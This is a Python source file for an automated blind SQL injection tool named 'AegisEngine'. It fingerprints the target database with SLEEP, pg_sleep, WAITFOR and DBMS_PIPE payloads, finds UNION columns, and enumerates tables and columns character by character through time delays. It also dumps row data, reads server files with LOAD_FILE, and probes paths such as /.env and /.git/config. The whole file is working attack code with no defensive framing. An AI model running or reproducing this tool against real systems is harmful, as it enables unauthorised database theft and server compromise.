import requests
import time
import sys
import os
import re
import urllib3
import json
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class AegisEngine:
    def __init__(self, target, param, method="GET", delay=3, quiet=False):
        self.target = target.rstrip('/')
        self.param = param
        self.method = method
        self.delay = delay
        self.quiet = quiet
        self.timeout_base = 5
        self.timeout_sleep = delay + 3
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Aegis/7.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
        })
        self.baseline_length = None
        self.baseline_text = None

    def _send(self, url, timeout=None):
        if timeout is None:
            timeout = self.timeout_sleep
        try:
            t0 = time.perf_counter()
            resp = self.session.get(url, timeout=timeout)
            elapsed = time.perf_counter() - t0
            return resp, elapsed
        except requests.exceptions.Timeout:
            return None, self.timeout_sleep + 1
        except requests.exceptions.ConnectionError:
            return None, 0
        except Exception:
            return None, 0

    def send_payload(self, payload, timeout=None):
        if timeout is None:
            timeout = self.timeout_sleep
        encoded = quote(payload, safe='')
        url = f"{self.target}?{self.param}={encoded}"
        return self._send(url, timeout)

    def get_baseline(self):
        try:
            resp = self.session.get(self.target, timeout=5)
            self.baseline_length = len(resp.text)
            self.baseline_text = resp.text
            return resp
        except Exception:
            self.baseline_length = 0
            return None

    def check_delay(self, payload, expected_delay=None):
        if expected_delay is None:
            expected_delay = self.delay
        resp, elapsed = self.send_payload(payload)
        threshold = expected_delay - 0.5 if expected_delay > 1 else expected_delay * 0.5
        return elapsed >= threshold

    def check_delay_consensus(self, payload, retries=3):
        wins = 0
        for _ in range(retries):
            if self.check_delay(payload):
                wins += 1
            if wins >= 2:
                return True
        return False

    def test_condition(self, sql_condition, retries=1):
        payload = f"' AND IF({sql_condition},SLEEP({self.delay}),0)-- -"
        if retries > 1:
            return self.check_delay_consensus(payload, retries)
        return self.check_delay(payload)

    def waf_check(self):
        dangerous = "' OR 1=1-- -"
        resp, elapsed = self.send_payload(dangerous, timeout=3)
        if resp and resp.status_code in [403, 406, 429, 500]:
            yield json.dumps({"type": "log", "msg": f"[!] WAF detected: HTTP {resp.status_code}"})
            return True
        yield json.dumps({"type": "log", "msg": "[+] No WAF detected"})
        return False

    def binary_search_char(self, query_template, position, min_ascii=32, max_ascii=126, retries=1):
        lo, hi = min_ascii, max_ascii
        while lo <= hi:
            mid = (lo + hi) // 2
            sql = query_template.format(pos=position, mid=mid)
            payload = f"' AND IF(ASCII(SUBSTRING(({sql}),{position},1))>{mid},SLEEP({self.delay}),0)-- -"
            if retries > 1:
                if self.check_delay_consensus(payload, retries):
                    lo = mid + 1
                else:
                    hi = mid - 1
            else:
                if self.check_delay(payload):
                    lo = mid + 1
                else:
                    hi = mid - 1

        if lo > max_ascii:
            return None

        sql = query_template.format(pos=position, mid=0)
        verify_payload = f"' AND IF(ASCII(SUBSTRING(({sql}),{position},1))={lo},SLEEP({self.delay}),0)-- -"
        if self.check_delay_consensus(verify_payload, 3):
            return chr(lo)

        return None

    def extract_string(self, query, max_length=256, label=""):
        yield json.dumps({"type": "log", "msg": f"\n[+] Extracting {label}..."})

        length = 0
        for i in range(1, max_length + 1):
            sql_cond = f"LENGTH(({query}))={i}"
            if self.test_condition(sql_cond):
                length = i
                break

        if length == 0:
            yield json.dumps({"type": "log", "msg": f"[-] Could not determine length of {label}"})
            return ""

        yield json.dumps({"type": "log", "msg": f"    Length: {length}"})

        result = ""
        for pos in range(1, length + 1):
            ch = self.binary_search_char(query, pos)
            if ch:
                result += ch
                yield json.dumps({"type": "progress", "msg": f"    {label}: {result}"})
            else:
                yield json.dumps({"type": "log", "msg": f"\n[-] Failed to extract character at position {pos}"})
                break

        yield json.dumps({"type": "result", "label": label, "value": result})
        return result

    def phase1_fingerprint(self):
        yield json.dumps({"type": "log", "msg": "[*] PHASE 1 — Database Fingerprinting Started"})

        tests = {
            "MySQL/MariaDB (SLEEP)": ("' AND SLEEP({})-- -", self.delay),
            "MySQL/MariaDB (BENCHMARK)": ("' AND BENCHMARK(100000000,MD5('x'))-- -", 1.5),
            "PostgreSQL (pg_sleep)": ("'; SELECT pg_sleep({})-- -", self.delay),
            "PostgreSQL (AND pg_sleep)": ("' AND 1=(SELECT 1 FROM pg_sleep({}))-- -", self.delay),
            "MSSQL (WAITFOR)": ("'; WAITFOR DELAY '0:0:{}'-- -", self.delay),
            "Oracle (DBMS_PIPE)": ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{})-- -", self.delay),
        }

        detected_db = None
        for db_type, (payload_tmpl, expected) in tests.items():
            payload = payload_tmpl.format(self.delay)
            resp, elapsed = self.send_payload(payload, timeout=self.delay + 5)
            if elapsed >= expected - 0.5:
                yield json.dumps({"type": "log", "msg": f"  ✓ {db_type}: DELAY CONFIRMED ({elapsed:.2f}s)"})
                detected_db = db_type
                break
            else:
                yield json.dumps({"type": "log", "msg": f"  ✗ {db_type}: No delay ({elapsed:.2f}s)"})

        if detected_db and "MySQL" in detected_db:
            yield json.dumps({"type": "log", "msg": "\n  [*] Fingerprinting MySQL version..."})
            versions = {
                "5.5":        ("' AND IF(MID(VERSION(),1,3)='5.5',SLEEP({}),0)-- -", self.delay),
                "5.6":        ("' AND IF(MID(VERSION(),1,3)='5.6',SLEEP({}),0)-- -", self.delay),
                "5.7":        ("' AND IF(MID(VERSION(),1,3)='5.7',SLEEP({}),0)-- -", self.delay),
                "8.0":        ("' AND IF(MID(VERSION(),1,3)='8.0',SLEEP({}),0)-- -", self.delay),
                "10.11 (MariaDB)": ("' AND IF(MID(VERSION(),1,5)='10.11',SLEEP({}),0)-- -", self.delay),
                "10.6 (MariaDB)":  ("' AND IF(MID(VERSION(),1,4)='10.6',SLEEP({}),0)-- -", self.delay),
                "5.5 (MariaDB)":   ("' AND IF(MID(VERSION(),1,5)='5.5.5',SLEEP({}),0)-- -", self.delay),
            }
            version_detected = "Unknown"
            for ver, (tmpl, exp) in versions.items():
                if self.check_delay(tmpl.format(self.delay)):
                    version_detected = ver
                    yield json.dumps({"type": "log", "msg": f"    → Version matches: {ver}"})
                    break
            yield json.dumps({"type": "log", "msg": f"\n  [→] {detected_db} — Version: {version_detected}"})
            yield json.dumps({"type": "final_result", "db": detected_db, "version": version_detected})
            return detected_db, version_detected

        yield json.dumps({"type": "log", "msg": f"\n  [→] Database: {detected_db or 'Unknown'}"})
        yield json.dumps({"type": "final_result", "db": detected_db or "Unknown", "version": "Unknown"})
        return detected_db or "Unknown", "Unknown"

    def phase2_union_detect(self):
        yield json.dumps({"type": "log", "msg": "[*] PHASE 2 — UNION Column Detection"})
        self.get_baseline()
        baseline_len = self.baseline_length or 0
        prefixes = ["'", "1'", "')", "\"", "1\"", "\")", "'))"]
        comments = ["-- -", "--", "#"]

        yield json.dumps({"type": "log", "msg": "\n  [*] Method A: UNION SELECT NULL — content-length comparison..."})
        for prefix in prefixes[:3]:
            for comment in comments[:2]:
                for n in range(1, 26):
                    nulls = ",".join(["NULL"] * n)
                    payload = f"{prefix} UNION SELECT {nulls}{comment}"
                    resp, elapsed = self.send_payload(payload, timeout=self.timeout_base)
                    if resp and resp.status_code == 200:
                        resp_len = len(resp.text)
                        if abs(resp_len - baseline_len) < 80:
                            yield json.dumps({"type": "log", "msg": f"      UNION SELECT {n}xNULL with {repr(prefix)} + {repr(comment)}: len={resp_len} (baseline={baseline_len}) — MATCH"})
                            for pos in range(1, n + 1):
                                parts = []
                                for i in range(1, n + 1):
                                    parts.append("'AEGISMARKER'" if i == pos else "NULL")
                                probe = f"{prefix} UNION SELECT {','.join(parts)}{comment}"
                                r2, _ = self.send_payload(probe, timeout=self.timeout_base)
                                if r2 and "AEGISMARKER" in r2.text:
                                    yield json.dumps({"type": "log", "msg": f"      ✓ String column at position {pos}/{n}!"})
                                    yield json.dumps({"type": "final_result", "cols": n, "str_pos": pos, "prefix": prefix, "comment": comment})
                                    return n, pos, prefix, comment

        yield json.dumps({"type": "log", "msg": "\n  [*] Method B: ORDER BY probes..."})
        for prefix in ["'", "1'", "\""]:
            for comment in comments:
                for n in [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]:
                    payload = f"{prefix} ORDER BY {n}{comment}"
                    resp, elapsed = self.send_payload(payload, timeout=self.timeout_base)
                    if resp and resp.status_code == 200:
                        resp_len = len(resp.text)
                        if abs(resp_len - baseline_len) < 80:
                            yield json.dumps({"type": "log", "msg": f"      ORDER BY {n} with {repr(prefix)} + {repr(comment)}: OK"})
                            yield json.dumps({"type": "final_result", "cols": n, "str_pos": 1, "prefix": prefix, "comment": comment})
                            return n, 1, prefix, comment

        yield json.dumps({"type": "log", "msg": "  [-] UNION extraction not possible (blind only)"})
        yield json.dumps({"type": "final_result", "cols": 0})
        return 0, 0, "", ""

    def phase3_extract(self, query):
        yield json.dumps({"type": "log", "msg": f"[*] PHASE 3 — Custom Query Extraction"})
        yield from self.extract_string(query, label=query)

    def phase4_table_enumeration(self, max_tables=15):
        yield json.dumps({"type": "log", "msg": "[*] PHASE 4 — Table Enumeration"})

        table_count = 0
        for i in range(1, 101):
            if self.test_condition(f"(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())={i}"):
                table_count = i
                break

        yield json.dumps({"type": "log", "msg": f"\n[+] Total tables in current database: {table_count}"})
        if table_count == 0:
            yield json.dumps({"type": "log", "msg": "[-] Could not determine table count"})
            yield json.dumps({"type": "final_result", "tables": []})
            return []

        tables = []
        for idx in range(min(table_count, max_tables)):
            query = f"SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT {idx},1"
            if not self.check_delay(f"' AND IF(LENGTH(({query}))>0,SLEEP({self.delay}),0)-- -"):
                continue

            tbl_len = 0
            for l in range(1, 65):
                if self.test_condition(f"LENGTH(({query}))={l}"):
                    tbl_len = l
                    break
            if tbl_len == 0:
                continue

            tbl_name = ""
            for pos in range(1, tbl_len + 1):
                ch = self.binary_search_char(query, pos)
                if ch:
                    tbl_name += ch
                    yield json.dumps({"type": "progress", "msg": f"    Table[{idx}]: {tbl_name}"})
                else:
                    break

            if tbl_name:
                tables.append(tbl_name)
                yield json.dumps({"type": "log", "msg": f"    → {tbl_name}"})

        yield json.dumps({"type": "log", "msg": f"\n[+] Tables found: {tables}"})
        yield json.dumps({"type": "final_result", "tables": tables})
        return tables

    def phase5_column_enumeration(self, table_name):
        yield json.dumps({"type": "log", "msg": f"[*] PHASE 5 — Column Enumeration for table: {table_name}"})
        escaped = table_name.replace("'", "\\'")

        col_count = 0
        for i in range(1, 51):
            if self.test_condition(f"(SELECT COUNT(*) FROM information_schema.columns WHERE table_name='{escaped}')={i}"):
                col_count = i
                break

        if col_count == 0:
            yield json.dumps({"type": "log", "msg": f"[-] Could not determine column count for {table_name}"})
            yield json.dumps({"type": "final_result", "columns": []})
            return []

        yield json.dumps({"type": "log", "msg": f"\n[+] Table '{table_name}' has {col_count} columns"})

        columns = []
        for idx in range(col_count):
            query = f"SELECT column_name FROM information_schema.columns WHERE table_name='{escaped}' LIMIT {idx},1"
            col_name = yield from self.extract_string(query, 64, label=f"{table_name}.col[{idx}]")
            if col_name:
                columns.append(col_name)
                yield json.dumps({"type": "log", "msg": f"    → Column[{idx}]: {col_name}"})

        yield json.dumps({"type": "log", "msg": f"\n[+] Columns: {columns}"})
        yield json.dumps({"type": "final_result", "columns": columns})
        return columns

    def phase6_data_extraction(self, table, columns, max_rows=5):
        if isinstance(columns, str):
            columns = [c.strip() for c in columns.split(',')]
            
        yield json.dumps({"type": "log", "msg": f"[*] PHASE 6 — Data Extraction: {table} ({', '.join(columns)})"})
        escaped_t = table.replace("'", "\\'")

        row_count = 0
        for i in range(1, 1001):
            if self.test_condition(f"(SELECT COUNT(*) FROM {escaped_t})={i}"):
                row_count = i
                break

        yield json.dumps({"type": "log", "msg": f"    Rows: {row_count}"})
        if row_count == 0:
            yield json.dumps({"type": "final_result", "rows": []})
            return []

        if len(columns) > 1:
            concat = f"CONCAT({',0x3a,'.join(columns)})"
        else:
            concat = columns[0]

        rows = []
        for row in range(min(row_count, max_rows)):
            query = f"SELECT {concat} FROM {escaped_t} LIMIT {row},1"
            value = yield from self.extract_string(query, 256, label=f"{table}[{row}]")
            if value:
                rows.append(value)
                yield json.dumps({"type": "log", "msg": f"    Row[{row}]: {value}"})

        yield json.dumps({"type": "final_result", "rows": rows})
        return rows

    def phase8_post_exploitation(self, file_path):
        yield json.dumps({"type": "log", "msg": f"[*] PHASE 8 — Post Exploitation: Reading {file_path}"})
        escaped = file_path.replace("'", "\\'")

        exists = self.test_condition(f"LENGTH(LOAD_FILE('{escaped}'))>0")
        if not exists:
            yield json.dumps({"type": "log", "msg": "    ✗ File not found or no FILE privilege"})
            return ""

        file_len = 0
        for l in [100, 500, 1000, 5000, 10000, 50000]:
            if self.test_condition(f"LENGTH(LOAD_FILE('{escaped}'))<={l}"):
                file_len = l
                break

        yield json.dumps({"type": "log", "msg": f"    File size ≈ {file_len} bytes"})
        content = yield from self.extract_string(f"LOAD_FILE('{escaped}')", min(file_len, 500), label="Content")
        return content

    def phase9_additional_discovery(self):
        yield json.dumps({"type": "log", "msg": "[*] PHASE 9 — Path Discovery"})
        paths = [
            "/admin", "/wp-admin", "/config", "/backup", "/.git/config",
            "/robots.txt", "/sitemap.xml", "/api", "/swagger", "/.env",
            "/wp-config.php.bak", "/phpinfo.php", "/info.php", "/test.php",
            "/db.sql", "/dump.sql", "/backup.sql",
        ]
        found = []
        for path in paths:
            try:
                resp = self.session.get(f"{self.target}{path}", timeout=3)
                if resp.status_code in [200, 301, 302, 403]:
                    yield json.dumps({"type": "log", "msg": f"    ✓ {path} → {resp.status_code} ({len(resp.text)} bytes)"})
                    found.append((path, resp.status_code, len(resp.text)))
                elif resp.status_code == 401:
                    yield json.dumps({"type": "log", "msg": f"    ? {path} → {resp.status_code} (auth required)"})
                    found.append((path, resp.status_code, 0))
            except:
                pass
        yield json.dumps({"type": "log", "msg": f"[+] Discovery complete: {len(found)} paths found"})
        return found
